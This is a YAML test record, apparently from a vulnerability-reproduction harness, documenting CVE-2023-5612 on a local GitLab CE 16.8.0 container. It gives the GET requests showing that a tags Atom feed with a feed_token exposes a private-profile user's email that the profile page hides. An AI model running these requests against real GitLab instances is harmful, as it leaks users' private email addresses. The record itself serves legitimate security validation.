---
id: E-GL-EMAIL-DISCLOSURE-001-01
title: "Tags feed private-email disclosure reproduction on CE 16.8.0"
scenario_ref: S-GL-EMAIL-DISCLOSURE-001
objective: >
  Validate whether private-profile user email stays hidden in baseline profile view
  but leaks via tags Atom feed serialization.
base_setup:
  description: "Viewer accesses victim profile page after victim sets private profile."
  actor: "viewer user (authenticated, non-owner)"
base_action:
  steps:
    - order: 1
      description: "GET victim profile page."
      request:
        method: GET
        path: "/${VICTIM_USERNAME}"
base_expected:
  outcome: "Victim email is not visible in profile page output."
  invariants:
    - invariant: INV-GL-EMAIL-VISIBILITY-ENFORCED
      expected_state: HOLDS
att_setup:
  description: "Same viewer requests tags feed for victim public project."
  actor: "same viewer user"
att_action:
  steps:
    - order: 1
      description: "GET project tags page and extract feed URL with feed_token."
      request:
        method: GET
        path: "/${PROJECT_PATH}/-/tags"
    - order: 2
      description: "GET feed URL with format=atom."
      request:
        method: GET
        path: "/${PROJECT_PATH}/-/tags?feed_token=<token>&format=atom"
att_expected:
  outcome: "Feed should not disclose victim email."
  invariants:
    - invariant: INV-GL-FEED-RESPECTS-PRIVACY
      expected_state: HOLDS
    - invariant: INV-GL-FEED-FIELD-DISCLOSURE-AUTHORIZED
      expected_state: HOLDS
observations:
  executed_at: "2026-03-02T03:06:15Z"
  environment: "Docker target gitlab/gitlab-ce:16.8.0-ce.0 at http://localhost:8941."
  evidence_files:
    - "/tmp/cve5612_results.json"
    - "/tmp/cve5612_feed.atom"
    - "/tmp/cve5612_victim_profile.html"
  base_results:
    status_code: 200
    response_body: "Victim profile page contained private-profile marker and did not include victim email."
  att_results:
    tags_page_status: 200
    feed_status: 200
    response_body: "Atom feed contained <author><email>victim...@example.com</email>."
  delta:
    summary: >
      Baseline profile output hides victim email while feed serialization exposes the
      same private email to the viewer.
    differences:
      - aspect: "Email field disclosure"
        baseline: "No victim email in profile output."
        attack: "Victim email present in feed author.email."
        significance: "Privacy control not consistently enforced across surfaces."
    invariant_states:
      - invariant: INV-GL-EMAIL-VISIBILITY-ENFORCED
        state: VIOLATED
        evidence: "Feed output reveals victim email while profile view keeps it hidden."
      - invariant: INV-GL-FEED-RESPECTS-PRIVACY
        state: VIOLATED
        evidence: "Tags feed includes private email in author element."
      - invariant: INV-GL-FEED-FIELD-DISCLOSURE-AUTHORIZED
        state: VIOLATED
        evidence: "Per-field disclosure gate on email is bypassed in feed serializer."
verdict:
  result: VIOLATION_CONFIRMED
  summary: >
    CVE-2023-5612 behavior reproduced on pre-patch CE 16.8.0: private email was
    disclosed in tags Atom feed despite private-profile baseline behavior.
  confidence: HIGH
status: DRAFT
version: "0.1.0"
---
